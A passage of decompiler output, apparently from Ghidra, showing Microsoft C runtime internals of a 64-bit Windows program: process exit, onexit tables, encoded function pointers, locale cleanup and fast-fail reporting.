   <lambda_ad1ced32f4ac17aa236e5ef05d6b3b7c> & __ptr64,class
   <lambda_f7424dd8d45958661754dc4f2697e9c3> && __ptr64) __ptr64
    public: void __cdecl __crt_seh_guarded_call<void>::operator()<class
   <lambda_d80eeec6fff315bfe5c115232f3240e3>,class <lambda_6e4b09c48022b2350581041d5f6b0c4c> &
   __ptr64,class <lambda_2358e3775559c9db80273638284d5e45> >(class
   <lambda_d80eeec6fff315bfe5c115232f3240e3> && __ptr64,class
   <lambda_6e4b09c48022b2350581041d5f6b0c4c> & __ptr64,class
   <lambda_2358e3775559c9db80273638284d5e45> && __ptr64) __ptr64
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

void operator()<>(undefined8 param_1,int *param_2,undefined8 *param_3,int *param_4)

{
  __acrt_lock(*param_2);
  FUN_14000e01c(param_3);
  __acrt_unlock(*param_4);
  return;
}


// Function: FUN_14000e01c

/* WARNING: Function: _guard_dispatch_icall replaced with injection: guard_dispatch_icall */

void FUN_14000e01c(undefined8 *param_1)

{
  byte bVar1;
  undefined *puVar2;
  
  if (DAT_14004c3d8 != '\0') {
    return;
  }
  LOCK();
  DAT_14004c3c8 = 1;
  UNLOCK();
  if (*(int *)*param_1 == 0) {
    if (DAT_14004c3d0 != DAT_14004b040) {
      bVar1 = (byte)DAT_14004b040 & 0x3f;
      (*(code *)((DAT_14004b040 ^ DAT_14004c3d0) >> bVar1 |
                (DAT_14004b040 ^ DAT_14004c3d0) << 0x40 - bVar1))(0,0,0);
    }
    puVar2 = &DAT_14004c420;
  }
  else {
    if (*(int *)*param_1 != 1) goto LAB_14000e08b;
    puVar2 = &DAT_14004c438;
  }
  FUN_14000e7f4(puVar2);
LAB_14000e08b:
  if (*(int *)*param_1 == 0) {
    FUN_14000df70((undefined8 *)&DAT_14001f420,(undefined8 *)&DAT_14001f440);
  }
  FUN_14000df70((undefined8 *)&DAT_14001f448,(undefined8 *)&DAT_14001f450);
  if (*(int *)param_1[1] == 0) {
    DAT_14004c3d8 = '\x01';
    *(undefined1 *)param_1[2] = 1;
  }
  return;
}


// Function: FUN_14000e0dc

void FUN_14000e0dc(uint param_1,undefined4 param_2,int param_3)

{
  code *pcVar1;
  bool bVar2;
  uint uVar3;
  HMODULE pHVar4;
  undefined7 extraout_var;
  int *piVar5;
  undefined4 local_res10 [2];
  int local_res18 [2];
  undefined1 local_res20 [8];
  undefined1 local_38 [4];
  int local_34 [3];
  undefined8 local_28;
  undefined4 *local_20;
  int *local_18;
  undefined1 *local_10;
  
  local_28 = 0xfffffffffffffffe;
  local_res10[0] = param_2;
  local_res18[0] = param_3;
  if (param_3 == 0) {
    pHVar4 = GetModuleHandleW((LPCWSTR)0x0);
    if ((((pHVar4 != (HMODULE)0x0) && ((short)pHVar4->unused == 0x5a4d)) &&
        (piVar5 = (int *)((longlong)&pHVar4->unused + (longlong)pHVar4[0xf].unused),
        *piVar5 == 0x4550)) &&
       ((((short)piVar5[6] == 0x20b && (0xe < (uint)piVar5[0x21])) && (piVar5[0x3e] != 0)))) {
      FUN_14000e1f0(param_1);
    }
  }
  local_res20[0] = 0;
  local_20 = local_res10;
  local_18 = local_res18;
  local_10 = local_res20;
  local_34[0] = 2;
  local_34[1] = 2;
  operator()<>(local_38,local_34 + 1,&local_20,local_34);
  if (local_res18[0] == 0) {
    bVar2 = FUN_140015868();
    if ((int)CONCAT71(extraout_var,bVar2) == 1) {
      bVar2 = false;
    }
    else {
      uVar3 = FUN_140015834();
      bVar2 = (char)uVar3 == '\0';
    }
    if (local_res18[0] == 0) {
      FUN_14000e1c0(param_1,bVar2);
      pcVar1 = (code *)swi(3);
      (*pcVar1)();
      return;
    }
  }
  return;
}


// Function: FUN_14000e1c0

void FUN_14000e1c0(UINT param_1,char param_2)

{
  HANDLE hProcess;
  
  if (param_2 != '\0') {
    hProcess = GetCurrentProcess();
    TerminateProcess(hProcess,param_1);
  }
  FUN_14000e1f0(param_1);
                    /* WARNING: Subroutine does not return */
  ExitProcess(param_1);
}


// Function: FUN_14000e1f0

/* WARNING: Function: _guard_dispatch_icall replaced with injection: guard_dispatch_icall */

void FUN_14000e1f0(uint param_1)

{
  BOOL BVar1;
  FARPROC pFVar2;
  HMODULE local_res10 [3];
  
  local_res10[0] = (HMODULE)0x0;
  BVar1 = GetModuleHandleExW(0,L"mscoree.dll",local_res10);
  if ((BVar1 != 0) &&
     (pFVar2 = GetProcAddress(local_res10[0],"CorExitProcess"), pFVar2 != (FARPROC)0x0)) {
    (*pFVar2)((ulonglong)param_1);
  }
  if (local_res10[0] != (HMODULE)0x0) {
    FreeLibrary(local_res10[0]);
  }
  return;
}


// Function: FUN_14000e254

void FUN_14000e254(undefined8 param_1)

{
  DAT_14004c3d0 = param_1;
  return;
}


// Function: _cexit

/* Library Function - Single Match
    _cexit
   
   Library: Visual Studio 2019 Release */

void __cdecl _cexit(void)

{
  FUN_14000e0dc(0,0,1);
  return;
}


// Function: FUN_14000e27c

void FUN_14000e27c(uint param_1)

{
  FUN_14000e0dc(param_1,2,0);
  return;
}


// Function: FUN_14000e288

void FUN_14000e288(ulonglong param_1)

{
  byte bVar1;
  
  if (DAT_14004c3d0 == DAT_14004b040) {
    bVar1 = 0x40 - ((byte)DAT_14004b040 & 0x3f) & 0x3f;
    DAT_14004c3d0 = (param_1 >> bVar1 | param_1 << 0x40 - bVar1) ^ DAT_14004b040;
    return;
  }
                    /* WARNING: Subroutine does not return */
  FUN_14000ea20();
}


// Function: FUN_14000e2c4

void FUN_14000e2c4(uint param_1)

{
  FUN_14000e0dc(param_1,0,0);
  return;
}


// Function: _set_fmode

/* Library Function - Single Match
    _set_fmode
   
   Library: Visual Studio 2012 Release */

errno_t __cdecl _set_fmode(int _Mode)

{
  errno_t eVar1;
  __acrt_ptd *p_Var2;
  
  if (((_Mode - 0x4000U & 0xffff3fff) == 0) && (_Mode != 0xc000)) {
    LOCK();
    UNLOCK();
    eVar1 = 0;
    DAT_14004cbe8 = _Mode;
  }
  else {
    p_Var2 = FUN_14000f0a0();
    *(undefined4 *)p_Var2 = 0x16;
    FUN_14000eef8();
    eVar1 = 0x16;
  }
  return eVar1;
}


// Function: FUN_14000e310

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined1 FUN_14000e310(void)

{
  DAT_14004c400 = GetCommandLineA();
  _DAT_14004c408 = GetCommandLineW();
  return 1;
}


// Function: FUN_14000e338

undefined * FUN_14000e338(void)

{
  return &DAT_14004c3e8;
}


// Function: FUN_14000e340

undefined8 * FUN_14000e340(void)

{
  return &DAT_14004c3f0;
}


// Function: operator()<class_<lambda_410d79af7f07d98d83a3f525b3859a53>,class_<lambda_3e16ef9562a7dcce91392c22ab16ea36>&___ptr64,class_<lambda_38119f0e861e05405d8a144b9b982f0a>_>

/* Library Function - Single Match
    public: void __cdecl __crt_seh_guarded_call<void>::operator()<class
   <lambda_410d79af7f07d98d83a3f525b3859a53>,class <lambda_3e16ef9562a7dcce91392c22ab16ea36> &
   __ptr64,class <lambda_38119f0e861e05405d8a144b9b982f0a> >(class
   <lambda_410d79af7f07d98d83a3f525b3859a53> && __ptr64,class
   <lambda_3e16ef9562a7dcce91392c22ab16ea36> & __ptr64,class
   <lambda_38119f0e861e05405d8a144b9b982f0a> && __ptr64) __ptr64
   
   Libraries: Visual Studio 2017 Release, Visual Studio 2019 Release */

void __thiscall
__crt_seh_guarded_call<void>::
operator()<class_<lambda_410d79af7f07d98d83a3f525b3859a53>,class_<lambda_3e16ef9562a7dcce91392c22ab16ea36>&___ptr64,class_<lambda_38119f0e861e05405d8a144b9b982f0a>_>
          (__crt_seh_guarded_call<void> *this,<lambda_410d79af7f07d98d83a3f525b3859a53> *param_1,
          <lambda_3e16ef9562a7dcce91392c22ab16ea36> *param_2,
          <lambda_38119f0e861e05405d8a144b9b982f0a> *param_3)

{
  undefined **ppuVar1;
  longlong *plVar2;
  
  __acrt_lock(*(int *)param_1);
  for (plVar2 = &DAT_14004cb90; plVar2 != &DAT_14004cb98; plVar2 = plVar2 + 1) {
    if ((undefined **)*plVar2 != &PTR_DAT_14004b240) {
      ppuVar1 = _updatetlocinfoEx_nolock(plVar2,&PTR_DAT_14004b240);
      *plVar2 = (longlong)ppuVar1;
    }
  }
  __acrt_unlock(*(int *)param_3);
  return;
}


// Function: FUN_14000e3b8

undefined4 FUN_14000e3b8(void)

{
  undefined4 uVar1;
  
  uVar1 = DAT_14004c410;
  LOCK();
  DAT_14004c410 = 1;
  UNLOCK();
  return uVar1;
}


// Function: __acrt_uninitialize_locale

/* Library Function - Single Match
    __acrt_uninitialize_locale
   
   Libraries: Visual Studio 2017 Release, Visual Studio 2019 Release */

void __acrt_uninitialize_locale(void)

{
  <lambda_3e16ef9562a7dcce91392c22ab16ea36> local_res8 [8];
  undefined4 local_res10 [2];
  undefined4 local_res18 [4];
  
  local_res10[0] = 4;
  local_res18[0] = 4;
  __crt_seh_guarded_call<void>::
  operator()<class_<lambda_410d79af7f07d98d83a3f525b3859a53>,class_<lambda_3e16ef9562a7dcce91392c22ab16ea36>&___ptr64,class_<lambda_38119f0e861e05405d8a144b9b982f0a>_>
            ((__crt_seh_guarded_call<void> *)local_res8,
             (<lambda_410d79af7f07d98d83a3f525b3859a53> *)local_res18,local_res8,
             (<lambda_38119f0e861e05405d8a144b9b982f0a> *)local_res10);
  return;
}


// Function: _configthreadlocale

/* Library Function - Single Match
    _configthreadlocale
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

int __cdecl _configthreadlocale(int _Flag)

{
  uint uVar1;
  longlong lVar2;
  __acrt_ptd *p_Var3;
  uint uVar4;
  
  lVar2 = FUN_140010d6c();
  uVar1 = *(uint *)(lVar2 + 0x3a8);
  if (_Flag == -1) {
    DAT_14004b990 = 0xffffffff;
  }
  else if (_Flag != 0) {
    if (_Flag == 1) {
      uVar4 = uVar1 | 2;
    }
    else {
      if (_Flag != 2) {
        p_Var3 = FUN_14000f0a0();
        *(undefined4 *)p_Var3 = 0x16;
        FUN_14000eef8();
        return -1;
      }
      uVar4 = uVar1 & 0xfffffffd;
    }
    *(uint *)(lVar2 + 0x3a8) = uVar4;
  }
  return 2 - (uint)((uVar1 & 2) != 0);
}


// Function: FUN_14000e460

undefined4 FUN_14000e460(void)

{
  return DAT_14004c414;
}


// Function: FUN_14000e470

uint FUN_14000e470(uint param_1)

{
  uint uVar1;
  __acrt_ptd *p_Var2;
  
  if (param_1 < 2) {
    LOCK();
    UNLOCK();
    uVar1 = DAT_14004c414;
    DAT_14004c414 = param_1;
  }
  else {
    p_Var2 = FUN_14000f0a0();
    *(undefined4 *)p_Var2 = 0x16;
    FUN_14000eef8();
    uVar1 = 0xffffffff;
  }
  return uVar1;
}


// Function: FUN_14000e49c

undefined * FUN_14000e49c(void)

{
  return &DAT_14004c418;
}


// Function: operator()<>

/* Library Function - Multiple Matches With Same Base Name
    public: int __cdecl __crt_seh_guarded_call<int>::operator()<class
   <lambda_638799b9deba96c50f710eeac98168cd>,class <lambda_22ebabd17bc4fa466a2aca6d8deb888d> &
   __ptr64,class <lambda_a6f7d7db0129f75315ebf26d50c089f1> >(class
   <lambda_638799b9deba96c50f710eeac98168cd> && __ptr64,class
   <lambda_22ebabd17bc4fa466a2aca6d8deb888d> & __ptr64,class
   <lambda_a6f7d7db0129f75315ebf26d50c089f1> && __ptr64) __ptr64
    public: int __cdecl __crt_seh_guarded_call<int>::operator()<class
   <lambda_b8c45f8f788dd370798f47cfe8ac3a86>,class <lambda_4e60a939b0d047cfe11ddc22648dfba9> &
   __ptr64,class <lambda_332c3edc96d0294ec56c57d38c1cdfd5> >(class
   <lambda_b8c45f8f788dd370798f47cfe8ac3a86> && __ptr64,class
   <lambda_4e60a939b0d047cfe11ddc22648dfba9> & __ptr64,class
   <lambda_332c3edc96d0294ec56c57d38c1cdfd5> && __ptr64) __ptr64
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

ulonglong operator()<>(undefined8 param_1,int *param_2,undefined8 *param_3,int *param_4)

{
  ulonglong uVar1;
  
  __acrt_lock(*param_2);
  uVar1 = FUN_14000e51c(param_3);
  __acrt_unlock(*param_4);
  return uVar1 & 0xffffffff;
}


// Function: operator()<>

/* Library Function - Multiple Matches With Same Base Name
    public: int __cdecl __crt_seh_guarded_call<int>::operator()<class
   <lambda_638799b9deba96c50f710eeac98168cd>,class <lambda_22ebabd17bc4fa466a2aca6d8deb888d> &
   __ptr64,class <lambda_a6f7d7db0129f75315ebf26d50c089f1> >(class
   <lambda_638799b9deba96c50f710eeac98168cd> && __ptr64,class
   <lambda_22ebabd17bc4fa466a2aca6d8deb888d> & __ptr64,class
   <lambda_a6f7d7db0129f75315ebf26d50c089f1> && __ptr64) __ptr64
    public: int __cdecl __crt_seh_guarded_call<int>::operator()<class
   <lambda_7777bce6b2f8c936911f934f8298dc43>,class <lambda_f03950bc5685219e0bcd2087efbe011e> &
   __ptr64,class <lambda_3883c3dff614d5e0c5f61bb1ac94921c> >(class
   <lambda_7777bce6b2f8c936911f934f8298dc43> && __ptr64,class
   <lambda_f03950bc5685219e0bcd2087efbe011e> & __ptr64,class
   <lambda_3883c3dff614d5e0c5f61bb1ac94921c> && __ptr64) __ptr64
    public: int __cdecl __crt_seh_guarded_call<int>::operator()<class
   <lambda_8b90c8310d35b3462fe809c44bbb350d>,class <lambda_c1ccdfe150d00dafd355d15f2a9edeaa> &
   __ptr64,class <lambda_e797892004ba4c0bb152531b9d8c3715> >(class
   <lambda_8b90c8310d35b3462fe809c44bbb350d> && __ptr64,class
   <lambda_c1ccdfe150d00dafd355d15f2a9edeaa> & __ptr64,class
   <lambda_e797892004ba4c0bb152531b9d8c3715> && __ptr64) __ptr64
    public: int __cdecl __crt_seh_guarded_call<int>::operator()<class
   <lambda_b8c45f8f788dd370798f47cfe8ac3a86>,class <lambda_4e60a939b0d047cfe11ddc22648dfba9> &
   __ptr64,class <lambda_332c3edc96d0294ec56c57d38c1cdfd5> >(class
   <lambda_b8c45f8f788dd370798f47cfe8ac3a86> && __ptr64,class
   <lambda_4e60a939b0d047cfe11ddc22648dfba9> & __ptr64,class
   <lambda_332c3edc96d0294ec56c57d38c1cdfd5> && __ptr64) __ptr64
     5 names - too many to list
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

ulonglong operator()<>(undefined8 param_1,int *param_2,undefined8 *param_3,int *param_4)

{
  ulonglong uVar1;
  
  __acrt_lock(*param_2);
  uVar1 = FUN_14000e6cc(param_3);
  __acrt_unlock(*param_4);
  return uVar1 & 0xffffffff;
}


// Function: FUN_14000e51c

undefined8 FUN_14000e51c(undefined8 *param_1)

{
  LPVOID pvVar1;
  undefined8 uVar2;
  byte bVar3;
  ulonglong *puVar4;
  ulonglong uVar5;
  LPVOID pvVar6;
  ulonglong uVar7;
  ulonglong uVar8;
  ulonglong *puVar9;
  ulonglong *puVar10;
  
  puVar4 = *(ulonglong **)*param_1;
  if (puVar4 == (ulonglong *)0x0) {
LAB_14000e6ae:
    uVar2 = 0xffffffff;
  }
  else {
    bVar3 = (byte)DAT_14004b040 & 0x3f;
    pvVar6 = (LPVOID)((DAT_14004b040 ^ *puVar4) >> bVar3 | (DAT_14004b040 ^ *puVar4) << 0x40 - bVar3
                     );
    puVar10 = (ulonglong *)
              ((DAT_14004b040 ^ puVar4[1]) >> bVar3 | (DAT_14004b040 ^ puVar4[1]) << 0x40 - bVar3);
    puVar4 = (ulonglong *)
             ((DAT_14004b040 ^ puVar4[2]) >> bVar3 | (DAT_14004b040 ^ puVar4[2]) << 0x40 - bVar3);
    if (puVar10 == puVar4) {
      uVar5 = (longlong)puVar4 - (longlong)pvVar6 >> 3;
      uVar7 = uVar5;
      if (0x200 < uVar5) {
        uVar7 = 0x200;
      }
      uVar8 = uVar7 + uVar5;
      if (uVar7 + uVar5 == 0) {
        uVar8 = 0x20;
      }
      if (uVar8 < uVar5) {
LAB_14000e5be:
        uVar8 = uVar5 + 4;
        pvVar1 = _recalloc_base(pvVar6,uVar8,8);
        FUN_14000f150((LPVOID)0x0);
        if (pvVar1 == (LPVOID)0x0) goto LAB_14000e6ae;
      }
      else {
        pvVar1 = _recalloc_base(pvVar6,uVar8,8);
        FUN_14000f150((LPVOID)0x0);
        if (pvVar1 == (LPVOID)0x0) goto LAB_14000e5be;
      }
      pvVar6 = pvVar1;
      uVar7 = DAT_14004b040;
      puVar10 = (ulonglong *)((longlong)pvVar6 + uVar5 * 8);
      puVar4 = (ulonglong *)((longlong)pvVar6 + uVar8 * 8);
      uVar5 = (ulonglong)((longlong)puVar4 + (7 - (longlong)puVar10)) >> 3;
      if (puVar4 < puVar10) {
        uVar5 = 0;
      }
      puVar9 = puVar10;
      if (uVar5 != 0) {
        for (; uVar5 != 0; uVar5 = uVar5 - 1) {
          *puVar9 = uVar7;
          puVar9 = puVar9 + 1;
        }
      }
    }
    bVar3 = -((byte)DAT_14004b040 & 0x3f) & 0x3f;
    *puVar10 = (*(ulonglong *)param_1[1] >> bVar3 | *(ulonglong *)param_1[1] << 0x40 - bVar3) ^
               DAT_14004b040;
    bVar3 = -((byte)DAT_14004b040 & 0x3f) & 0x3f;
    **(ulonglong **)*param_1 =
         ((ulonglong)pvVar6 >> bVar3 | (longlong)pvVar6 << 0x40 - bVar3) ^ DAT_14004b040;
    bVar3 = -((byte)DAT_14004b040 & 0x3f) & 0x3f;
    *(ulonglong *)(*(longlong *)*param_1 + 8) =
         ((ulonglong)(puVar10 + 1) >> bVar3 | (longlong)(puVar10 + 1) << 0x40 - bVar3) ^
         DAT_14004b040;
    bVar3 = 0x40 - ((byte)DAT_14004b040 & 0x3f) & 0x3f;
    uVar2 = 0;
    *(ulonglong *)(*(longlong *)*param_1 + 0x10) =
         ((ulonglong)puVar4 >> bVar3 | (longlong)puVar4 << 0x40 - bVar3) ^ DAT_14004b040;
  }
  return uVar2;
}


// Function: FUN_14000e6cc

/* WARNING: Function: _guard_dispatch_icall replaced with injection: guard_dispatch_icall */

undefined8 FUN_14000e6cc(undefined8 *param_1)

{
  ulonglong uVar1;
  undefined8 uVar2;
  ulonglong uVar3;
  ulonglong *puVar4;
  byte bVar5;
  sbyte sVar6;
  uint uVar7;
  ulonglong *puVar8;
  ulonglong *puVar9;
  ulonglong *puVar10;
  ulonglong uVar11;
  ulonglong *puVar12;
  ulonglong *puVar13;
  
  uVar1 = DAT_14004b040;
  puVar8 = *(ulonglong **)*param_1;
  if (puVar8 == (ulonglong *)0x0) {
    uVar2 = 0xffffffff;
  }
  else {
    bVar5 = (byte)DAT_14004b040 & 0x3f;
    puVar10 = (ulonglong *)
              ((DAT_14004b040 ^ *puVar8) >> bVar5 | (DAT_14004b040 ^ *puVar8) << 0x40 - bVar5);
    puVar8 = (ulonglong *)
             ((DAT_14004b040 ^ puVar8[1]) >> bVar5 | (DAT_14004b040 ^ puVar8[1]) << 0x40 - bVar5);
    if ((longlong)puVar10 - 1U < 0xfffffffffffffffe) {
      uVar7 = (uint)DAT_14004b040 & 0x3f;
      puVar9 = puVar8;
      uVar3 = DAT_14004b040;
      puVar13 = puVar10;
      while (puVar8 = puVar8 + -1, puVar10 <= puVar8) {
        if (*puVar8 != uVar1) {
          uVar3 = *puVar8 ^ uVar3;
          *puVar8 = uVar1;
          (*(code *)(uVar3 >> (sbyte)uVar7 | uVar3 << 0x40 - (sbyte)uVar7))();
          uVar7 = (uint)DAT_14004b040 & 0x3f;
          uVar11 = DAT_14004b040 ^ **(ulonglong **)*param_1;
          uVar3 = DAT_14004b040 ^ (*(ulonglong **)*param_1)[1];
          sVar6 = (sbyte)uVar7;
          puVar12 = (ulonglong *)(uVar11 >> sVar6 | uVar11 << 0x40 - sVar6);
          puVar4 = (ulonglong *)(uVar3 >> sVar6 | uVar3 << 0x40 - sVar6);
          uVar3 = DAT_14004b040;
          if ((puVar12 != puVar13) || (puVar4 != puVar9)) {
            puVar8 = puVar4;
            puVar9 = puVar4;
            puVar10 = puVar12;
            puVar13 = puVar12;
          }
        }
      }
      if (puVar10 != (ulonglong *)0xffffffffffffffff) {
        FUN_14000f150(puVar10);
        uVar3 = DAT_14004b040;
      }
      **(ulonglong **)*param_1 = uVar3;
      *(ulonglong *)(*(longlong *)*param_1 + 8) = uVar3;
      *(ulonglong *)(*(longlong *)*param_1 + 0x10) = uVar3;
    }
    uVar2 = 0;
  }
  return uVar2;
}


// Function: FUN_14000e7e4

void FUN_14000e7e4(undefined8 param_1)

{
  _register_onexit_function(&DAT_14004c420,param_1);
  return;
}


// Function: FUN_14000e7f4

void FUN_14000e7f4(undefined8 param_1)

{
  undefined8 local_res8;
  undefined1 local_res10 [8];
  int local_res18 [2];
  int local_res20 [2];
  undefined8 *local_18;
  undefined8 local_10;
  
  local_10 = 0xfffffffffffffffe;
  local_18 = &local_res8;
  local_res18[0] = 2;
  local_res20[0] = 2;
  local_res8 = param_1;
  operator()<>(local_res10,local_res20,&local_18,local_res18);
  return;
}


// Function: _initialize_onexit_table

/* Library Function - Single Match
    _initialize_onexit_table
   
   Library: Visual Studio 2019 Release */

undefined8 _initialize_onexit_table(longlong *param_1)

{
  longlong lVar1;
  
  lVar1 = DAT_14004b040;
  if (param_1 == (longlong *)0x0) {
    return 0xffffffff;
  }
  if (*param_1 == param_1[2]) {
    *param_1 = DAT_14004b040;
    param_1[1] = lVar1;
    param_1[2] = lVar1;
  }
  return 0;
}


// Function: _register_onexit_function

/* Library Function - Single Match
    _register_onexit_function
   
   Library: Visual Studio 2019 Release */

void _register_onexit_function(undefined8 param_1,undefined8 param_2)

{
  undefined8 local_res8;
  undefined8 local_res10;
  undefined1 local_res18 [8];
  int local_res20 [2];
  int local_28 [2];
  undefined8 *local_20;
  undefined8 *local_18;
  
  local_20 = &local_res8;
  local_18 = &local_res10;
  local_res20[0] = 2;
  local_28[0] = 2;
  local_res8 = param_1;
  local_res10 = param_2;
  operator()<>(local_res18,local_28,&local_20,local_res20);
  return;
}


// Function: FUN_14000e8bc

undefined8 FUN_14000e8bc(void)

{
  undefined8 uVar1;
  
  _initialize_onexit_table((longlong *)&DAT_14004c420);
  uVar1 = _initialize_onexit_table((longlong *)&DAT_14004c438);
  return CONCAT71((int7)((ulonglong)uVar1 >> 8),1);
}


// Function: FUN_14000e8e0

undefined1 FUN_14000e8e0(void)

{
  FUN_14000ded4();
  return 1;
}


// Function: FUN_14000e8f0

undefined1 FUN_14000e8f0(void)

{
  undefined8 uVar1;
  
  uVar1 = DAT_14004b040;
  FUN_14000ed9c(DAT_14004b040);
  FUN_140016650(uVar1);
  FUN_140016784(uVar1);
  FUN_14000d7b0(uVar1);
  FUN_14000e254(uVar1);
  return 1;
}


// Function: FUN_14000e938

undefined8 FUN_14000e938(void)

{
  uint uVar1;
  ulonglong uVar2;
  
  LOCK();
  uVar1 = *DAT_14004cbd8;
  uVar2 = (ulonglong)uVar1;
  *DAT_14004cbd8 = *DAT_14004cbd8 - 1;
  UNLOCK();
  if ((uVar1 == 1) && (DAT_14004cbd8 != (uint *)&DAT_14004b3b0)) {
    uVar2 = FUN_14000f150(DAT_14004cbd8);
    DAT_14004cbd8 = (uint *)&DAT_14004b3b0;
  }
  return CONCAT71((int7)(uVar2 >> 8),1);
}


// Function: FUN_14000e978

undefined1 FUN_14000e978(void)

{
  FUN_14000f150(DAT_14004cbb8);
  DAT_14004cbb8 = (LPVOID)0x0;
  FUN_14000f150(DAT_14004cbc0);
  DAT_14004cbc0 = (LPVOID)0x0;
  FUN_14000f150(DAT_14004c3f0);
  DAT_14004c3f0 = (LPVOID)0x0;
  FUN_14000f150(DAT_14004c3f8);
  DAT_14004c3f8 = (LPVOID)0x0;
  return 1;
}


// Function: FUN_14000e9d4

void FUN_14000e9d4(void)

{
  FUN_140016548(&PTR_LAB_140020880,(undefined8 *)&DAT_140020980);
  return;
}


// Function: __acrt_uninitialize

/* Library Function - Single Match
    __acrt_uninitialize
   
   Library: Visual Studio 2019 Release */

undefined8 __acrt_uninitialize(bool param_1)

{
  int iVar1;
  undefined8 in_RAX;
  undefined4 extraout_var;
  undefined8 uVar2;
  
  if (param_1) {
    if (DAT_14004c280 != 0) {
      iVar1 = common_flush_all(true);
      in_RAX = CONCAT44(extraout_var,iVar1);
    }
    return CONCAT71((int7)((ulonglong)in_RAX >> 8),1);
  }
  uVar2 = FUN_1400165c8(0x140020880,0x140020980);
  return uVar2;
}


// Function: FUN_14000ea20

/* WARNING: Function: _guard_dispatch_icall replaced with injection: guard_dispatch_icall */

void FUN_14000ea20(void)

{
  longlong lVar1;
  
  lVar1 = FUN_140010d6c();
  if (*(code **)(lVar1 + 0x18) != (code *)0x0) {
    (**(code **)(lVar1 + 0x18))();
  }
                    /* WARNING: Subroutine does not return */
  FUN_14000ea48();
}


// Function: FUN_14000ea48

void FUN_14000ea48(void)

{
  code *pcVar1;
  BOOL BVar2;
  longlong lVar3;
  undefined1 *puVar4;
  undefined1 auStack_28 [8];
  undefined1 auStack_20 [32];
  
  puVar4 = auStack_28;
  lVar3 = __acrt_get_sigabrt_handler();
  if (lVar3 != 0) {
    FUN_1400167a4(0x16);
  }
  if ((DAT_14004b1d8 & 2) != 0) {
    BVar2 = IsProcessorFeaturePresent(0x17);
    puVar4 = auStack_28;
    if (BVar2 != 0) {
      pcVar1 = (code *)swi(0x29);
      (*pcVar1)(7);
      puVar4 = auStack_20;
    }
    *(undefined8 *)(puVar4 + -8) = 0x14000ea93;
    FUN_14000ec2c(3,0x40000015,1);
  }
                    /* WARNING: Subroutine does not return */
  *(undefined **)(puVar4 + -8) = &UNK_14000ea9d;
  FUN_14000e27c(3);
}


// Function: FUN_14000eab0

undefined8 FUN_14000eab0(char *param_1,longlong param_2,longlong param_3)

{
  char cVar1;
  __acrt_ptd *p_Var2;
  char *pcVar3;
  
  if ((param_1 != (char *)0x0) && (param_2 != 0)) {
    if (param_3 != 0) {
      pcVar3 = param_1;
      do {
        cVar1 = pcVar3[param_3 - (longlong)param_1];
        *pcVar3 = cVar1;
        pcVar3 = pcVar3 + 1;
        if (cVar1 == '\0') {
          return 0;
        }
        param_2 = param_2 + -1;
      } while (param_2 != 0);
      *param_1 = '\0';
      p_Var2 = FUN_14000f0a0();
      *(undefined4 *)p_Var2 = 0x22;
      FUN_14000eef8();
      return 0x22;
    }
    *param_1 = '\0';
  }
  p_Var2 = FUN_14000f0a0();
  *(undefined4 *)p_Var2 = 0x16;
  FUN_14000eef8();
  return 0x16;
}


// Function: wcsncmp

/* Library Function - Single Match
    wcsncmp
   
   Library: Visual Studio 2005 Release */

int __cdecl wcsncmp(wchar_t *_Str1,wchar_t *_Str2,size_t _MaxCount)

{
  if (_MaxCount == 0) {
    return 0;
  }
  for (; ((_MaxCount = _MaxCount - 1, _MaxCount != 0 && (*_Str1 != L'\0')) && (*_Str1 == *_Str2));
      _Str1 = _Str1 + 1) {
    _Str2 = _Str2 + 1;
  }
  return (uint)(ushort)*_Str1 - (uint)(ushort)*_Str2;
}


// Function: FUN_14000eb74

__acrt_ptd * FUN_14000eb74(longlong *param_1)

{
  __acrt_ptd *p_Var1;
  longlong lVar2;
  DWORD local_res8 [2];
  
  p_Var1 = (__acrt_ptd *)*param_1;
  lVar2 = 0;
  if (p_Var1 == (__acrt_ptd *)0x0) {
    local_res8[0] = GetLastError();
    if ((char)param_1[2] == '\0') {
      param_1[1] = 0;
      *(undefined1 *)(param_1 + 2) = 1;
    }
    else {
      lVar2 = param_1[1];
    }
    p_Var1 = FUN_140010e5c(local_res8,lVar2);
    *param_1 = (longlong)p_Var1;
    SetLastError(local_res8[0]);
  }
  return p_Var1;
}


// Function: FUN_14000ebe0

longlong FUN_14000ebe0(longlong param_1,longlong param_2)

{
  DWORD dwErrCode;
  longlong lVar1;
  
  lVar1 = 0;
  if (*(char *)(param_2 + 0x10) == '\0') {
    dwErrCode = GetLastError();
    *(undefined8 *)(param_2 + 8) = 0;
    *(undefined1 *)(param_2 + 0x10) = 1;
    SetLastError(dwErrCode);
  }
  else {
    lVar1 = *(longlong *)(param_2 + 8);
  }
  return param_1 + lVar1 * 8;
}


// Function: FUN_14000ec2c

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

void FUN_14000ec2c(int param_1,DWORD param_2,DWORD param_3)

{
  BOOL BVar1;
  LONG LVar2;
  PRUNTIME_FUNCTION FunctionEntry;
  undefined1 local_res8 [8];
  undefined1 auStackY_608 [32];
  ulonglong local_5c8 [2];
  PVOID local_5b8;
  _EXCEPTION_POINTERS local_5b0;
  EXCEPTION_RECORD local_598;
  _CONTEXT local_4f8;
  ulonglong local_28;
  
  local_28 = DAT_14004b040 ^ (ulonglong)auStackY_608;
  if (param_1 != -1) {
    FUN_140005568();
  }
  FUN_14001d600((undefined1 (*) [32])&local_598,0,0x98);
  FUN_14001d600((undefined1 (*) [32])&local_4f8,0,0x4d0);
  local_5c8[1] = 0;
  local_5b0.ExceptionRecord = &local_598;
  local_5c8[0] = 0;
  local_5b8 = (PVOID)0x0;
  local_5b0.ContextRecord = &local_4f8;
  RtlCaptureContext(&local_4f8);
  FunctionEntry = RtlLookupFunctionEntry(local_4f8.Rip,local_5c8,(PUNWIND_HISTORY_TABLE)0x0);
  if (FunctionEntry != (PRUNTIME_FUNCTION)0x0) {
    RtlVirtualUnwind(0,local_5c8[0],local_4f8.Rip,FunctionEntry,&local_4f8,&local_5b8,local_5c8 + 1,
                     (PKNONVOLATILE_CONTEXT_POINTERS)0x0);
  }
  local_4f8.Rsp = (DWORD64)local_res8;
  local_598.ExceptionCode = param_2;
  local_598.ExceptionFlags = param_3;
